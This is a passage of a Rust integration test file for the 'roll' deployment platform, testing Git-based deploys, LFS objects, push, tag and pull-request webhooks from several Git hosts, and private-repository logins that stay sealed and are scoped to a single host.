    assert!(apps_control::config::parse("[app]\nfirewall = [{ action = \"allow\", path = \"/\" }]\n").is_err());
}

/// A Git URL service's Git LFS objects (`build.lfs`): asked of its LFS server, checked against the
/// pointer's sha256 and size, and built in the pointer's place; without it, the pointer stays.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_git_url_services_lfs_objects_are_built_in_place() {
    use sha2::Digest;
    let w = world().await;
    let asset = "binary model weights";
    let oid = hex::encode(sha2::Sha256::digest(asset.as_bytes()));
    let pointer = format!("version https://git-lfs.github.com/spec/v1\noid sha256:{oid}\nsize {}\n", asset.len());
    let git = Arc::new(GitHost::default());
    git.commit(&[("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "x"), ("model.bin", &pointer)]);
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = listener.local_addr().unwrap();
    let (o2, at2) = (oid.clone(), at);
    let lfs = axum::Router::new()
        .route("/git/acme/site/info/lfs/objects/batch", axum::routing::post(move || {
            let (oid, at) = (o2.clone(), at2);
            async move { axum::Json(json!({ "objects": [{ "oid": oid, "size": 20, "actions": { "download": { "href": format!("http://{at}/lfs/{oid}") } } }] })) }
        }))
        .route("/lfs/{oid}", axum::routing::get(move || async move { asset }));
    let app = code_git::router(git.clone(), code_git::ServerConfig::default()).merge(lfs);
    tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
    let url = format!("http://{at}/git/acme/site");
    for (name, on) in [("with", true), ("without", false)] {
        let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": name, "source": {"kind": "git", "url": url}, "build": {"lfs": on} }))).await;
        assert_eq!(st, StatusCode::CREATED, "{svc}");
        assert_eq!(settled(&w, svc["id"].as_str().unwrap(), "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await["status"], "active");
        let contents = w.fake.build_files.lock().last().cloned().unwrap();
        assert_eq!(contents.get("model.bin").map(String::as_str), Some(if on { asset } else { pointer.as_str() }), "{name}");
    }
}

/// A public Git URL: made on its default branch's head, fetched shallowly and built, and a new
/// commit there deploys once (`watch_git`); a branch it hasn't is refused when it's made.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_public_git_url_deploys_its_branch_and_follows_new_commits() {
    let w = world().await;
    let git = Arc::new(GitHost::default());
    let first = git.commit(&[("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "require('http')")]);
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}/git/acme/site", listener.local_addr().unwrap());
    let app = code_git::router(git.clone(), code_git::ServerConfig::default());
    tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
    // What it would build as, before anything is made.
    let (st, plan) = call(&w.api, "POST", "/v1/apps/plan", Some(json!({ "git": url }))).await;
    assert_eq!((st, plan["provider"].as_str()), (StatusCode::OK, Some("node")), "{plan}");
    let body = |branch: Option<&str>| json!({ "project": w.project, "name": "site", "source": {"kind": "git", "url": url}, "branch": branch, "variables": {"FAKE_ECHO": "ROLL_GIT_COMMIT,ROLL_GIT_BRANCH"} });
    let (st, v) = call(&w.api, "POST", "/v1/apps/services", Some(body(Some("nope")))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{v}");
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(body(None))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let d1 = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!((d1["status"].as_str(), d1["revision"].as_str(), d1["plan"]["provider"].as_str()), (Some("active"), Some(first.as_str()), Some("node")), "{d1}");
    let (_, out) = visit_deployment(&w, &host(&svc["environments"][0]["url"]), d1["id"].as_str().unwrap()).await;
    assert_eq!((&out["vars"]["ROLL_GIT_COMMIT"], &out["vars"]["ROLL_GIT_BRANCH"]), (&json!(first), &json!("main")), "{out}");
    assert!(w.apps.watch_git().await.is_empty(), "main is where it runs");
    let second = git.commit(&[("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "require('http') // v2")]);
    let started = w.apps.watch_git().await;
    assert_eq!(started.len(), 1, "one deploy for the new commit");
    let d2 = settled(&w, &id, "production", &started[0]).await;
    assert_eq!((d2["status"].as_str(), d2["revision"].as_str(), d2["trigger"].as_str()), (Some("active"), Some(second.as_str()), Some("push")), "{d2}");
    assert!(w.apps.watch_git().await.is_empty(), "deployed: nothing more to do");
    // Its hook is the repository's push webhook: a push to main deploys that commit at once,
    // once however often it's delivered; another branch and GitHub's ping deploy nothing.
    let (_, h) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/hook"), None).await;
    let hook = h["path"].as_str().unwrap().to_string();
    let third = git.commit_saying(&[("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "require('http') // v3")], "fix the header\n\nlonger text");
    let push = json!({ "ref": "refs/heads/main", "after": third, "head_commit": { "message": "fix the header\n\nlonger text" } });
    let (st, d3) = call(&w.api, "POST", &hook, Some(push.clone())).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{d3}");
    assert_eq!((d3["revision"].as_str(), d3["message"].as_str(), d3["trigger"].as_str()), (Some(third.as_str()), Some("fix the header"), Some("push")), "{d3}");
    assert_eq!(call(&w.api, "POST", &hook, Some(push)).await.1["id"], d3["id"], "a redelivery is the same deploy");
    let (st, v) = call(&w.api, "POST", &hook, Some(json!({ "ref": "refs/heads/feature", "after": third }))).await;
    assert!(st == StatusCode::OK && v["ignored"].as_str().unwrap().contains("no environment follows it"), "{v}");
    assert_eq!(call(&w.api, "POST", &hook, Some(json!({ "zen": "Keep it logically awesome.", "hook_id": 1 }))).await.1["ignored"], "pong");
    assert_eq!(settled(&w, &id, "production", d3["id"].as_str().unwrap()).await["status"], "active");
    // What it brought since what ran before it, from the host (Render's for GitLab and Bitbucket).
    let (st, c) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys/{}/commits", d3["id"].as_str().unwrap()), None).await;
    assert_eq!((st, c["commits"].as_array().map(Vec::len), c["commits"][0]["summary"].as_str(), c["complete"].as_bool()), (StatusCode::OK, Some(1), Some("fix the header"), Some(true)), "{c}");
    // Another branch deployed once by its name (Render's manual deploy): its head, said in the
    // message; a name the repository hasn't is a 400.
    git.branches.lock().insert("feature-x".into(), second.parse().unwrap());
    let deploys = format!("/v1/apps/services/{id}/environments/production/deploys");
    let (st, d) = call(&w.api, "POST", &deploys, Some(json!({ "revision": "feature-x" }))).await;
    assert!(st == StatusCode::ACCEPTED && d["revision"] == second.as_str() && d["message"].as_str().unwrap().starts_with("branch feature-x at "), "{d}");
    assert_eq!(settled(&w, &id, "production", d["id"].as_str().unwrap()).await["status"], "active");
    assert_eq!(call(&w.api, "POST", &deploys, Some(json!({ "revision": "nope" }))).await.0, StatusCode::BAD_REQUEST);
    // What a repository sends that isn't a branch push deploys nothing: a tag, another event,
    // a body that isn't a push. GitHub's default form encoding is read as its JSON is.
    let raw = |ct: &'static str, event: Option<&'static str>, body: String| {
        let mut r = Request::builder().method("POST").uri(hook.clone()).header("content-type", ct);
        if let Some(e) = event {
            r = r.header("x-github-event", e);
        }
        r.body(Body::from(body)).unwrap()
    };
    let answer = |r: Request<Body>| {
        let api = w.api.clone();
        async move {
            let resp = api.oneshot(r).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    let (st, v) = answer(raw("application/json", Some("push"), json!({ "ref": "refs/tags/v1", "after": third }).to_string())).await;
    assert!(st == StatusCode::OK && v["ignored"].as_str().unwrap().contains("no environment deploys it"), "{v}");
    let (st, v) = answer(raw("application/json", Some("issues"), json!({ "action": "opened" }).to_string())).await;
    assert!(st == StatusCode::OK && v["ignored"].as_str().unwrap().contains("isn't a push"), "{v}");
    let (st, v) = answer(raw("application/json", None, json!({ "star": true }).to_string())).await;
    assert!(st == StatusCode::OK && v["ignored"] == "not a push", "{v}");
    let fourth = git.commit(&[("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "require('http') // v4")]);
    let form = format!("payload={}", url::form_urlencoded::byte_serialize(json!({ "ref": "refs/heads/main", "after": fourth, "head_commit": { "message": "form encoded" } }).to_string().as_bytes()).collect::<String>());
    let (st, d4) = answer(raw("application/x-www-form-urlencoded", Some("push"), form)).await;
    assert_eq!((st, d4["revision"].as_str()), (StatusCode::ACCEPTED, Some(fourth.as_str())), "{d4}");
    settled(&w, &id, "production", d4["id"].as_str().unwrap()).await;
    // The watch reads a commit's message as the hook does: `[skip ci]` isn't deployed.
    git.commit_saying(&[("README.md", "docs")], "docs only [skip ci]");
    assert!(w.apps.watch_git().await.is_empty(), "its message says [skip ci]");
    // Watch paths: a commit that changes none of them (the live commit's tree against its) isn't
    // deployed, by the watch or the hook; one that does is.
    let (st, v) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"build": {"watch": ["server.js"]}}))).await;
    assert_eq!(st, StatusCode::OK, "{v}");
    let pkg = ("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#);
    let docs = git.commit(&[pkg, ("server.js", "require('http') // v4"), ("README.md", "more docs")]);
    assert!(w.apps.watch_git().await.is_empty(), "only README.md changed");
    let (st, v) = call(&w.api, "POST", &hook, Some(json!({ "ref": "refs/heads/main", "after": docs }))).await;
    assert!(st == StatusCode::OK && v["ignored"].as_str().unwrap().contains("watches"), "{v}");
    let code = git.commit(&[pkg, ("server.js", "require('http') // v5"), ("README.md", "more docs")]);
    let started = w.apps.watch_git().await;
    assert_eq!(started.len(), 1, "server.js changed");
    assert_eq!(settled(&w, &id, "production", &started[0]).await["revision"].as_str(), Some(code.as_str()));
    // With roll previews on the node, a push to a branch no environment follows is handed to it,
    // once the repository says the branch is there (or gone, for a deletion): a body naming
    // another commit hands nothing on.
    let pushes = Arc::new(FakePushes::default());
    w.apps.set_git_pushes(pushes.clone());
    git.branches.lock().insert("feature".into(), code.parse().unwrap());
    let (st, v) = call(&w.api, "POST", &hook, Some(json!({ "ref": "refs/heads/feature", "after": code, "head_commit": { "message": "try it" }, "sender": { "login": "renovate[bot]" } }))).await;
    assert!(st == StatusCode::OK && v["ignored"].as_str().unwrap().contains("roll previews"), "{v}");
    // Who pushed, for roll previews' `skip_authors` (untrusted: never for trust).
    assert_eq!(pushes.0.lock()[0].pusher.as_deref(), Some("renovate[bot]"));
    let (_, v) = call(&w.api, "POST", &hook, Some(json!({ "ref": "refs/heads/feature", "after": first }))).await;
    assert!(v["ignored"].as_str().unwrap().contains("the repository has it at"), "{v}");
    let (_, v) = call(&w.api, "POST", &hook, Some(json!({ "ref": "refs/heads/gone", "after": "0".repeat(40), "deleted": true }))).await;
    assert!(v["ignored"].as_str().unwrap().contains("its preview goes"), "{v}");
    let got: Vec<_> = pushes.0.lock().iter().map(|p| (p.service.clone(), p.url.clone(), p.branch.clone(), p.sha.clone(), p.message.clone())).collect();
    assert_eq!(got, vec![(id.clone(), url.clone(), "feature".into(), Some(code.clone()), "try it".into()), (id.clone(), url.clone(), "gone".into(), None, String::new())]);
    // main is production's: deployed by apps as before, never handed on.
    let (st, _) = call(&w.api, "POST", &hook, Some(json!({ "ref": "refs/heads/main", "after": code }))).await;
    assert!(st.is_success() && pushes.0.lock().len() == 2);
    // A body naming an older commit (a leaked URL, or a delivery a newer push overtook) deploys
    // nothing: only where the branch is now does.
    let (st, v) = call(&w.api, "POST", &hook, Some(json!({ "ref": "refs/heads/main", "after": first }))).await;
    assert!(st == StatusCode::OK && v["ignored"].as_str().unwrap().contains("only its head deploys"), "{v}");
    // roll.toml's watch paths at the pushed commit (over the service's), and a Bitbucket push
    // that moves two branches: main deploys here, feature goes to previews.
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"build": {"watch": null}}))).await;
    let toml = ("roll.toml", "[app]\nwatch = [\"api.js\"]\n");
    let readme = git.commit(&[pkg, ("server.js", "require('http') // v5"), ("README.md", "even more docs"), toml]);
    let (_, v) = call(&w.api, "POST", &hook, Some(json!({ "ref": "refs/heads/main", "after": readme }))).await;
    assert!(v["ignored"].as_str().unwrap().contains("api.js"), "roll.toml's watch: {v}");
    let api = git.commit_saying(&[pkg, ("server.js", "require('http') // v5"), ("README.md", "even more docs"), toml, ("api.js", "x")], "add the api");
    let bitbucket = json!({ "push": { "changes": [
        { "new": { "type": "branch", "name": "main", "target": { "hash": api, "message": "add the api" } } },
        { "new": { "type": "branch", "name": "feature", "target": { "hash": code, "message": "try it" } } },
    ] } });
    let (st, d) = call(&w.api, "POST", &hook, Some(bitbucket)).await;
    assert_eq!((st, d["revision"].as_str(), d["message"].as_str()), (StatusCode::ACCEPTED, Some(api.as_str()), Some("add the api")), "{d}");
    assert_eq!(pushes.0.lock().len(), 3, "feature went to previews too");
    // One webhook for every environment: a push to the branch staging follows, posted to
    // production's hook, deploys staging.
    let (st, v) = call(&w.api, "PUT", &format!("/v1/apps/services/{id}/environments/staging"), Some(json!({"branch": "feature"}))).await;
    assert_eq!(st, StatusCode::OK, "{v}");
    let (st, d) = call(&w.api, "POST", &hook, Some(json!({ "ref": "refs/heads/feature", "after": code, "head_commit": { "message": "try it on staging" } }))).await;
    assert_eq!((st, d["environment"].as_str(), d["revision"].as_str()), (StatusCode::ACCEPTED, Some("staging"), Some(code.as_str())), "{d}");
    assert_eq!(pushes.0.lock().len(), 3, "a followed branch isn't a preview's");
    // The commit's own message decides `[skip ci]`, not the body's.
    let skip = git.commit_saying(&[pkg, ("server.js", "require('http') // v6"), ("README.md", "even more docs"), toml, ("api.js", "y")], "wip [skip ci]");
    let (_, v) = call(&w.api, "POST", &hook, Some(json!({ "ref": "refs/heads/main", "after": skip, "head_commit": { "message": "ship it" } }))).await;
    assert!(v["ignored"].as_str().unwrap().contains("[skip ci]"), "{v}");
    // Tags by pattern (Cloud Build's tag triggers): a tag there when it's set never deploys; a new
    // one deploys where the repository says it points, once, whatever the body names.
    git.tags.lock().insert("v1".into(), code.parse().unwrap());
    let staging = format!("/v1/apps/services/{id}/environments/staging");
    assert_eq!(call(&w.api, "PUT", &staging, Some(json!({"deploy_tags": "*"}))).await.0, StatusCode::BAD_REQUEST);
    let (st, e) = call(&w.api, "PUT", &staging, Some(json!({"deploy_tags": "v*"}))).await;
    assert_eq!((st, e["deploy_tags"].as_str()), (StatusCode::OK, Some("v*")), "{e}");
    let tag = |t: &str| json!({ "ref": format!("refs/tags/{t}"), "after": first });
    let (_, v) = call(&w.api, "POST", &hook, Some(tag("v1"))).await;
    assert!(v["ignored"].as_str().unwrap().contains("already"), "{v}");
    git.tags.lock().insert("v2".into(), api.parse().unwrap());
    let (st, d) = call(&w.api, "POST", &hook, Some(tag("v2"))).await;
    assert_eq!((st, d["environment"].as_str(), d["revision"].as_str(), d["message"].as_str()), (StatusCode::ACCEPTED, Some("staging"), Some(api.as_str()), Some("tag v2")), "{d}");
    settled(&w, &id, "staging", d["id"].as_str().unwrap()).await;
    assert!(call(&w.api, "POST", &hook, Some(tag("v2"))).await.1["ignored"].as_str().unwrap().contains("already"), "once");
    // A second tag on the same commit (an rc, then the release) is a deploy of its own.
    git.tags.lock().insert("v2-final".into(), api.parse().unwrap());
    let (st, d2) = call(&w.api, "POST", &hook, Some(tag("v2-final"))).await;
    assert!(st == StatusCode::ACCEPTED && d2["id"] != d["id"] && d2["message"] == "tag v2-final", "{d2}");
    settled(&w, &id, "staging", d2["id"].as_str().unwrap()).await;
    // With no hook, the five-minute watch finds new tags too: the newest by version order, the
    // older one marked as seen (never put live after it).
    git.tags.lock().insert("v9".into(), code.parse().unwrap());
    git.tags.lock().insert("v10".into(), api.parse().unwrap());
    let started = w.apps.watch_git().await;
    let mut tagged = Vec::new();
    for d in &started {
        let d = settled(&w, &id, "staging", d).await;
        if d["message"].as_str().is_some_and(|m| m.starts_with("tag ")) {
            tagged.push(d["message"].as_str().unwrap().to_string());
        }
    }
    assert_eq!(tagged, ["tag v10"], "{started:?}");
    for d in w.apps.watch_git().await {
        let d = settled(&w, &id, "staging", &d).await;
        assert!(!d["message"].as_str().unwrap_or("").starts_with("tag "), "nothing tagged again: {d}");
    }
    assert!(call(&w.api, "POST", &hook, Some(tag("v9"))).await.1["ignored"].as_str().unwrap().contains("already"), "v9 is seen, not deployed");
    assert_eq!(call(&w.api, "POST", &hook, Some(tag("release-1"))).await.1["ignored"].as_str().map(|s| s.contains("no environment deploys it")), Some(true));
    // Pull requests go to previews with their number, title and page: a same-repository one on
    // its branch, a fork's as `pull/N` once `refs/pull/N/head` agrees, a close with no commit.
    let pr = |action: &str, n: u64, branch: &str, sha: &str, head_repo: u64| {
        json!({ "action": action, "number": n, "pull_request": { "number": n, "title": "Try it", "user": { "login": "dependabot[bot]" }, "head": { "ref": branch, "sha": sha, "repo": { "id": head_repo } }, "base": { "repo": { "id": 1 } } } }).to_string()
    };
    // One from a branch an environment follows (staging's) is that environment's, not a preview.
    let (_, v) = answer(raw("application/json", Some("pull_request"), pr("opened", 6, "feature", &code, 1))).await;
    assert!(v["ignored"].as_str().unwrap().contains("an environment's branch"), "{v}");
    git.branches.lock().insert("topic".into(), code.parse().unwrap());
    let (st, v) = answer(raw("application/json", Some("pull_request"), pr("opened", 7, "topic", &code, 1))).await;
    assert!(st == StatusCode::OK && v["ignored"].as_str().unwrap().contains("handed to roll previews"), "{v}");
    git.pulls.lock().insert(8, first.parse().unwrap());
    let (_, v) = answer(raw("application/json", Some("pull_request"), pr("synchronize", 8, "main", &code, 2))).await;
    assert!(v["ignored"].as_str().unwrap().contains("refs/pull/8/head at"), "a fork's head that isn't refs/pull/8/head: {v}");
    answer(raw("application/json", Some("pull_request"), pr("synchronize", 8, "main", &first, 2))).await;
    answer(raw("application/json", Some("pull_request"), pr("closed", 8, "main", &first, 2))).await;
    let got: Vec<_> = pushes.0.lock()[3..].iter().map(|p| (p.branch.clone(), p.sha.clone(), p.pull.as_ref().map(|q| (q.number, q.fork, q.url.clone(), q.title.clone())))).collect();
    // Who opened it, for roll previews' `skip_authors` (untrusted: never for trust).
    assert_eq!(pushes.0.lock()[3].pull.as_ref().and_then(|q| q.author.clone()).as_deref(), Some("dependabot[bot]"));
    let page = |n: u64| format!("{url}/pull/{n}");
    assert_eq!(got, vec![
        ("topic".to_string(), Some(code.clone()), Some((7, false, page(7), "Try it".to_string()))),
        ("pull/8".to_string(), Some(first.clone()), Some((8, true, page(8), "Try it".to_string()))),
        ("pull/8".to_string(), None, Some((8, true, page(8), "Try it".to_string()))),
    ]);
    // GitLab's merge request: its own event and fields, its page under `/-/merge_requests/`.
    let mr = |user: (u64, &str), action: &str| json!({ "object_kind": "merge_request", "user": { "id": user.0, "username": user.1 }, "object_attributes": { "iid": 3, "title": "Try it on GitLab", "action": action, "author_id": 9, "source_branch": "topic", "source_project_id": 5, "target_project_id": 5, "last_commit": { "id": code } } }).to_string();
    let gitlab = |body: String| Request::builder().method("POST").uri(hook.clone()).header("content-type", "application/json").header("x-gitlab-event", "Merge Request Hook").body(Body::from(body)).unwrap();
    let (_, v) = answer(gitlab(mr((9, "renovate-bot"), "open"))).await;
    assert!(v["ignored"].as_str().unwrap().contains("handed to roll previews"), "{v}");
    let last = pushes.0.lock().last().cloned().unwrap();
    assert_eq!((last.branch.as_str(), last.pull.map(|p| (p.number, p.fork, p.url, p.author))), ("topic", Some((3, false, format!("{url}/-/merge_requests/3"), Some("renovate-bot".to_string())))));
    // A person's push to it: GitLab names the actor, not the opener, so no author.
    answer(gitlab(mr((10, "ana"), "update"))).await;
    assert_eq!(pushes.0.lock().last().cloned().unwrap().pull.map(|p| p.author), Some(None));
}

/// A private repository on any Git host: the service's own login (sealed, never returned, sent
/// only to the URL's host) is what its branch check, deploys and the watch fetch with.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_private_git_url_fetches_with_its_login() {
    // roll secrets, faked: one GIT_TOKEN, and one reference its caller may reveal.
    struct Tokens;
    static TOKEN: Mutex<String> = Mutex::new(String::new());
    #[async_trait]
    impl apps_control::integrations::SecretSource for Tokens {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn resolve(&self, _: &str, env: &str, _: &str) -> anyhow::Result<Vec<apps_control::integrations::SecretVar>> {
            assert_eq!(env, "production");
            Ok(vec![apps_control::integrations::SecretVar { folder: false, binding: None, name: "GIT_TOKEN".into(), value: TOKEN.lock().clone(), link: None, sensitive: true, plain: false }])
        }
        async fn bind_ref_runtime(&self, _: apps_control::integrations::Asker<'_>, _: &str, _: &str, reference: &str, runtime_env: &str) -> anyhow::Result<String> {
            assert_eq!(runtime_env, "production");
            anyhow::ensure!(reference == "roll://production/git/TOKEN", "you may not reveal {reference}");
            Ok("usr_ada@runtime:production".into())
        }
        async fn resolve_as(&self, _: &str, env: &str, _: &str, reference: &str, maker: &str) -> anyhow::Result<String> {
            assert_eq!((env, reference, maker), ("production", "roll://production/git/TOKEN", "usr_ada@runtime:production"));
            Ok(TOKEN.lock().clone())
        }
    }
    let w = world_full(|_| {}, false, |d| d.secrets = Arc::new(Tokens)).await;
    let git = Arc::new(GitHost::default());
    *git.login.lock() = Some(("deploy".into(), "glpat-sekret-token".into()));
    let pkg = ("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#);
    let first = git.commit(&[pkg, ("server.js", "require('http')")]);
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let url = format!("http://127.0.0.1:{port}/git/acme/private");
    let app = code_git::router(git.clone(), code_git::ServerConfig::default());
    tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
    let body = |login: Value| json!({ "project": w.project, "name": "private", "source": {"kind": "git", "url": url}, "git_login": login });
    let (st, v) = call(&w.api, "POST", "/v1/apps/services", Some(body(Value::Null))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "no login: {v}");
    let (st, v) = call(&w.api, "POST", "/v1/apps/services", Some(body(json!({"username": "deploy", "password": "wrong"})))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "a wrong one: {v}");
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(body(json!({"username": "deploy", "password": "glpat-sekret-token"})))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    assert_eq!(svc["git_login"], json!({"host": format!("127.0.0.1:{port}"), "username": "deploy"}));
    assert!(!svc.to_string().contains("sekret"));
    let id = svc["id"].as_str().unwrap().to_string();
    let d1 = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!((d1["status"].as_str(), d1["revision"].as_str()), (Some("active"), Some(first.as_str())), "{d1}");
    let raw = [std::fs::read(w.apps.cfg.home.join("apps.db")).unwrap(), std::fs::read(w.apps.cfg.home.join("apps.db-wal")).unwrap_or_default()].concat();
    assert!(!raw.windows(6).any(|x| x == b"sekret"), "sealed at rest");
    // The watch fetches with it too.
    let second = git.commit(&[pkg, ("server.js", "require('http') // v2")]);
    let started = w.apps.watch_git().await;
    assert_eq!(started.len(), 1);
    assert_eq!(settled(&w, &id, "production", &started[0]).await["revision"].as_str(), Some(second.as_str()));
    // Another repository never gets it, on the same host either: moving the source drops it.
    let (_, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"source": {"kind": "git", "url": format!("http://127.0.0.1:{port}/git/acme/other")}}))).await;
    assert_eq!(s["git_login"], Value::Null, "{s}");
    call(&w.api, "PUT", &format!("/v1/apps/services/{id}/git-login"), Some(json!({"username": "deploy", "password": "glpat-sekret-token"}))).await;
    // Nor another host.
    let (_, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"source": {"kind": "git", "url": format!("http://localhost:{port}/git/acme/private")}}))).await;
    assert_eq!(s["git_login"], Value::Null, "{s}");
    let (st, s) = call(&w.api, "PUT", &format!("/v1/apps/services/{id}/git-login"), Some(json!({"username": "deploy", "password": "glpat-sekret-token"}))).await;
    assert_eq!((st, s["git_login"]["host"].as_str()), (StatusCode::OK, Some(format!("localhost:{port}").as_str())), "{s}");
    assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{id}/git-login"), None).await.1["git_login"], Value::Null);
    // A password that's one of the project's secrets: read at each fetch, so a rotated token is
    // used at once and nothing is kept here.
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"source": {"kind": "git", "url": url}}))).await;
    *TOKEN.lock() = "glpat-sekret-token".into();
    let login = format!("/v1/apps/services/{id}/git-login");
    assert_eq!(call(&w.api, "PUT", &login, Some(json!({"username": "deploy", "password": "x", "secret": "GIT_TOKEN"}))).await.0, StatusCode::BAD_REQUEST, "not both");
    let (st, s) = call(&w.api, "PUT", &login, Some(json!({"username": "deploy", "secret": "GIT_TOKEN"}))).await;
    assert_eq!((st, &s["git_login"]["secret"]), (StatusCode::OK, &json!("GIT_TOKEN")), "{s}");
    *git.login.lock() = Some(("deploy".into(), "tok-2".into()));
    *TOKEN.lock() = "tok-2".into();
    let deploys = format!("/v1/apps/services/{id}/environments/production/deploys");
    let (st, d) = call(&w.api, "POST", &deploys, Some(json!({}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{d}");
    assert_eq!(settled(&w, &id, "production", d["id"].as_str().unwrap()).await["status"], "active");
    // A reference into roll secrets, bound to whoever sets it and read as them at each fetch;
    // one they may not reveal, or another environment's, is refused when it's set.
    assert_eq!(call(&w.api, "PUT", &login, Some(json!({"username": "deploy", "secret": "roll://production/git/OTHER"}))).await.0, StatusCode::FORBIDDEN);
    assert_eq!(call(&w.api, "PUT", &login, Some(json!({"username": "deploy", "secret": "roll://staging/git/TOKEN"}))).await.0, StatusCode::BAD_REQUEST);
    assert!(call(&w.api, "PUT", &login, Some(json!({"username": "deploy", "secret": "roll://production/git/TOKEN"}))).await.0.is_success());
    *git.login.lock() = Some(("deploy".into(), "tok-3".into()));
    *TOKEN.lock() = "tok-3".into();
    let (st, d) = call(&w.api, "POST", &deploys, Some(json!({}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{d}");
    assert_eq!(settled(&w, &id, "production", d["id"].as_str().unwrap()).await["status"], "active");
    // A secret that isn't there: fetched without a login, refused by the host.
    call(&w.api, "PUT", &login, Some(json!({"username": "deploy", "secret": "NOT_THERE"}))).await;
    assert_eq!(call(&w.api, "POST", &deploys, Some(json!({}))).await.0, StatusCode::BAD_REQUEST);
}

/// roll's GitHub App, faked: it sees `acme/site` (installation 42), hands out one token, and
/// records the commit statuses posted through it.
struct FakeGitHub {
    host: String,
    statuses: Mutex<Vec<(u64, String, String, String)>>,
    /// Deployments made (id, environment, production), then each state posted (id, state, url).
    deployments: Mutex<Vec<(u64, String, bool)>>,
    deployment_states: Mutex<Vec<(u64, String, Option<String>)>>,
    /// What every commit's checks say: `none`, `pending`, `passed` or a failed check's name.
    ci: Mutex<String>,
}

#[async_trait]
impl apps_control::integrations::GitHubApp for FakeGitHub {
    fn host(&self) -> Option<String> {
        Some(self.host.clone())
    }
    async fn installation_for(&self, owner: &str, repo: &str) -> anyhow::Result<Option<u64>> {
        Ok((owner, repo) == ("acme", "site")).map(|seen| seen.then_some(42))
    }
    async fn git_login(&self, installation: u64, _owner: &str, _repo: &str) -> anyhow::Result<(String, String)> {
        anyhow::ensure!(installation == 42, "not the installation");
        Ok(("x-access-token".into(), "ghs_installation".into()))
    }
    async fn status(&self, installation: u64, owner: &str, repo: &str, _sha: &str, s: &apps_control::integrations::CommitStatus) -> anyhow::Result<()> {
        self.statuses.lock().push((installation, format!("{owner}/{repo}"), s.context.clone(), s.state.to_string()));
        Ok(())
    }
    async fn deployment(&self, _installation: u64, _owner: &str, _repo: &str, _sha: &str, environment: &str, production: bool, _transient: bool) -> anyhow::Result<u64> {
        let mut d = self.deployments.lock();
        let id = d.len() as u64 + 1;
        d.push((id, environment.to_string(), production));
        Ok(d.len() as u64)
    }
    async fn deployment_status(&self, _installation: u64, _owner: &str, _repo: &str, deployment: u64, state: &str, url: Option<&str>, _description: &str) -> anyhow::Result<()> {
        self.deployment_states.lock().push((deployment, state.to_string(), url.map(str::to_string)));
        Ok(())
    }
    async fn ci(&self, installation: u64, _owner: &str, _repo: &str, _sha: &str) -> anyhow::Result<apps_control::integrations::Ci> {
        use apps_control::integrations::Ci;
        anyhow::ensure!(installation == 42, "not the installation");
        Ok(match self.ci.lock().as_str() {
            "none" => Ci::None,
            "pending" => Ci::Pending,
            "passed" => Ci::Passed,
            failed => Ci::Failed(failed.to_string()),
        })
    }
}

/// A private repository on roll's GitHub App's host: made without its first deploy, connected to
/// the App (only when it sees the repository), then fetched with the installation's token, its
/// deploys posting commit statuses through it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_git_url_service_connects_to_rolls_github_app() {
    let w = world().await;
    let git = Arc::new(GitHost::default());
    *git.login.lock() = Some(("x-access-token".into(), "ghs_installation".into()));
    let first = git.commit(&[("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "require('http')")]);
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let host = format!("127.0.0.1:{}", listener.local_addr().unwrap().port());
    // GitHub's paths are `/<owner>/<repo>`; the fake host's are under `/git/`.
    let inner = code_git::router(git.clone(), code_git::ServerConfig::default());
    let app = axum::Router::new().fallback(move |mut req: Request<Body>| {
        let inner = inner.clone();
        async move {
            let to = format!("/git{}", req.uri().path_and_query().map(|p| p.as_str()).unwrap_or("/"));
            *req.uri_mut() = to.parse().unwrap();
